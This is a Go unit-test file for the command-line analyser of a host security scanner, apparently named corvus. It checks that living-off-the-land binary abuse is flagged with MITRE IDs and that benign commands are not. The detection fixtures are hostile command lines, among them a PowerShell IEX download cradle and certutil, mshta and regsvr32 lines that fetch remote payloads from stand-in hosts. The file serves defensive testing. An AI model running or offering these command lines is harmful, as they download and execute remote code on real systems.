package process

import (
	"strings"
	"testing"

	"github.com/rayk0l/corvus/internal/core"
)

func TestBinKey(t *testing.T) {
	cases := map[string]string{
		"POWERSHELL.EXE": "powershell",
		"cmd.exe":        "cmd",
		" Wmic ":         "wmic",
		"chrome.exe":     "chrome",
	}
	for in, want := range cases {
		if got := binKey(in); got != want {
			t.Errorf("binKey(%q) = %q, want %q", in, got, want)
		}
	}
}

// Golden cases mirroring legacy-python/tests/test_process_cmdline.py intent.
func TestAnalyseCmdlineLOLBins(t *testing.T) {
	cases := []struct {
		bin      string
		cmdline  string
		exePath  string
		wantRisk core.RiskLevel
		wantMit  string
	}{
		{"powershell.exe", `powershell -enc SGVsbG8gd29ybGQ=`, "", core.RiskHigh, "T1059.001"},
		{"powershell.exe", `powershell -nop -w hidden -c IEX(New-Object Net.WebClient).downloadstring('http://x')`, "", core.RiskHigh, "T1059.001"},
		{"certutil.exe", `certutil -urlcache -f http://evil/x.exe x.exe`, "", core.RiskHigh, "T1105"},
		{"certutil.exe", `certutil -decode payload.b64 out.bin`, "", core.RiskHigh, "T1140"},
		{"mshta.exe", `mshta javascript:alert(1)`, "", core.RiskHigh, "T1218.005"},
		{"mshta.exe", `mshta http://evil.tld/a.hta`, "", core.RiskHigh, "T1218.005"},
		{"regsvr32.exe", `regsvr32 /s /n /u /i:http://evil/x.sct scrobj.dll`, "", core.RiskHigh, "T1218.010"},
		{"wmic.exe", `wmic process call create "cmd /c evil.exe"`, "", core.RiskHigh, "T1047"},
		{"rundll32.exe", `rundll32 javascript:\..\..\mshtml,RunHTMLApplication`, "", core.RiskHigh, "T1218.011"},
		{"cmd.exe", `cmd.exe /c powershell -enc AAAA`, "", core.RiskHigh, "T1059.003"},
	}
	for _, tc := range cases {
		got := analyseCmdline(tc.bin, tc.cmdline, tc.exePath)
		if len(got) == 0 {
			t.Errorf("%s: expected findings for %q, got none", tc.bin, tc.cmdline)
			continue
		}
		found := false
		for _, f := range got {
			if f.MitreID == tc.wantMit {
				found = true
				if f.Risk != tc.wantRisk {
					t.Errorf("%s: risk=%v want=%v (%s)", tc.bin, f.Risk, tc.wantRisk, f.Title)
				}
				break
			}
		}
		if !found {
			t.Errorf("%s: no finding with MITRE %s (got %d findings)", tc.bin, tc.wantMit, len(got))
		}
	}
}

func TestAnalyseCmdlineBenign(t *testing.T) {
	benign := [][]string{
		{"notepad.exe", `"C:\Windows\notepad.exe"`},
		{"powershell.exe", `powershell Get-Process`},
		{"cmd.exe", `cmd /c dir`},
		{"certutil.exe", `certutil -hashfile file.exe SHA256`},
	}
	for _, c := range benign {
		if got := analyseCmdline(c[0], c[1], ""); len(got) > 0 {
			t.Errorf("benign flagged: %s %s -> %v", c[0], c[1], got[0].Title)
		}
	}
}

func TestAnalyseCmdlineScopedSupportingSemantics(t *testing.T) {
	tests := []struct {
		name        string
		bin         string
		cmdline     string
		exePath     string
		wantKind    string
		wantWording string
	}{
		{
			name: "PowerShell NoProfile automation syntax",
			bin:  "powershell.exe", cmdline: `powershell.exe -NoProfile Get-Date`,
			wantKind: "process.powershell_no_profile", wantWording: "no-profile flag",
		},
		{
			name: "PowerShell network-capable method reference",
			bin:  "powershell.exe", cmdline: `powershell.exe Invoke-WebRequest -Uri https://intranet.example/package`,
			wantKind: "process.powershell_network_method", wantWording: "network-capable method name text",
		},
		{
			name: "PowerShell network-method superstring remains textual context",
			bin:  "powershell.exe", cmdline: `powershell.exe Write-Output 'DownloadFilename'`,
			wantKind: "process.powershell_network_method", wantWording: "network-capable method name text",
		},
		{
			name: "PowerShell ordinary Base64 decoding API",
			bin:  "powershell.exe", cmdline: `powershell.exe [Convert]::FromBase64String($configuration)`,
			wantKind: "process.powershell_frombase64string", wantWording: "frombase64string text",
		},
		{
			name: "PowerShell quoted FromBase64String remains textual context",
			bin:  "powershell.exe", cmdline: `powershell.exe Write-Output 'FromBase64String'`,
			wantKind: "process.powershell_frombase64string", wantWording: "frombase64string text",
		},
		{
			name: "BitsAdmin transfer configuration",
			bin:  "bitsadmin.exe", cmdline: `bitsadmin.exe /transfer deployment https://intranet.example/package C:\Deploy\package`,
			wantKind: "process.bitsadmin_transfer", wantWording: "/transfer option",
		},
		{
			name: "CMD text-processing pipeline",
			bin:  "cmd.exe", cmdline: `cmd.exe /c echo healthy | findstr healthy`,
			wantKind: "process.cmd_echo_pipe", wantWording: "echo pipeline syntax",
		},
		{
			name: "user-location Base64-like argument",
			bin:  "helper.exe", cmdline: `helper.exe --configuration ` + strings.Repeat("A", 104),
			exePath:  `C:\Users\alice\AppData\Local\Temp\helper.exe`,
			wantKind: "process.general_userland_base64like", wantWording: "base64-like text",
		},
		{
			name: "user-location hidden-window option",
			bin:  "updater.exe", cmdline: `updater.exe --hidden`,
			exePath:  `C:\Users\alice\AppData\Local\Temp\updater.exe`,
			wantKind: "process.general_userland_hidden", wantWording: "hidden-window option text",
		},
	}

	for _, tt := range tests {
		t.Run(tt.name, func(t *testing.T) {
			got := analyseCmdline(tt.bin, tt.cmdline, tt.exePath)
			if len(got) != 1 {
				t.Fatalf("analyseCmdline() emitted %d findings, want 1: %+v", len(got), got)
			}
			finding := got[0]
			if finding.Kind != tt.wantKind {
				t.Errorf("Kind = %q, want %q", finding.Kind, tt.wantKind)
			}
			if finding.EvidenceClass != core.EvidenceContext {
				t.Errorf("EvidenceClass = %q, want %q", finding.EvidenceClass, core.EvidenceContext)
			}
			if finding.Risk != core.RiskInfo {
				t.Errorf("Risk = %s, want %s", finding.Risk, core.RiskInfo)
			}
			if finding.Confidence != 80 {
				t.Errorf("Confidence = %d, want 80", finding.Confidence)
			}
			if finding.MitreID != "" {
				t.Errorf("MitreID = %q, want no unsupported technique mapping", finding.MitreID)
			}
			if _, present := finding.Details["pid_hint"]; present {
				t.Errorf("Details retained basename-only pid_hint: %+v", finding.Details)
			}
			if _, present := finding.Details["detection"]; present {
				t.Errorf("Details retained an abuse/suspiciousness label: %+v", finding.Details)
			}
			if finding.Details["cmdline"] != tt.cmdline {
				t.Errorf("cmdline detail changed before sensitive-evidence policy: %#v", finding.Details["cmdline"])
			}
			if finding.Remediation != "Review whether this command-line syntax is expected for the process." {
				t.Errorf("unexpected remediation for supporting observation: %q", finding.Remediation)
			}

			wording := strings.ToLower(finding.Title + "\n" + finding.Description)
			if !strings.Contains(wording, tt.wantWording) || !strings.Contains(wording, "observed command line") {
				t.Errorf("wording does not state the observed syntax: %q", wording)
			}
			for _, unsupported := range []string{"suspicious", "abuse", "malicious", "obfuscat", "payload", "downloaded", "fetched", "executed"} {
				if strings.Contains(wording, unsupported) {
					t.Errorf("wording %q contains unsupported term %q", wording, unsupported)
				}
			}

			assessment := core.Assess([]core.Result{{
				Scanner: moduleName, Required: true, Status: core.StatusSuccess, Findings: got,
			}}, true, false)
			if assessment.Verdict != core.VerdictNoIndicators {
				t.Errorf("supporting syntax observation changed assessment to %s", assessment.Verdict)
			}
		})
	}
}

func TestApplySensitiveEvidencePolicyRedactsCommandLine(t *testing.T) {
	const commandLine = `powershell.exe -NoProfile Get-Date`

	for _, tt := range []struct {
		name             string
		includeSensitive bool
		want             string
	}{
		{name: "redacted by default", want: "[redacted; rerun with --include-sensitive-evidence]"},
		{name: "included when requested", includeSensitive: true, want: commandLine},
	} {
		t.Run(tt.name, func(t *testing.T) {
			finding := core.Finding{Details: map[string]any{"cmdline": commandLine}}
			applySensitiveEvidencePolicy(&finding, tt.includeSensitive)
			if got := finding.Details["cmdline"]; got != tt.want {
				t.Fatalf("cmdline detail = %#v, want %q", got, tt.want)
			}
		})
	}
}

func TestGeneralUserlandURLDoesNotEmitFinding(t *testing.T) {
	got := analyseCmdline("updater.exe", `updater.exe --feed https://updates.example/feed`,
		`C:\Users\alice\AppData\Local\Temp\updater.exe`)
	if len(got) != 0 {
		t.Fatalf("user-location URL alone emitted findings: %+v", got)
	}
}

func TestGeneralSupportingPatternsRequireUserlandPath(t *testing.T) {
	for _, cmdline := range []string{
		`helper.exe --configuration ` + strings.Repeat("A", 104),
		`helper.exe --hidden`,
	} {
		if got := analyseCmdline("helper.exe", cmdline, `C:\Program Files\Helper\helper.exe`); len(got) != 0 {
			t.Errorf("non-userland process emitted general finding for %q: %+v", cmdline, got)
		}
	}
}
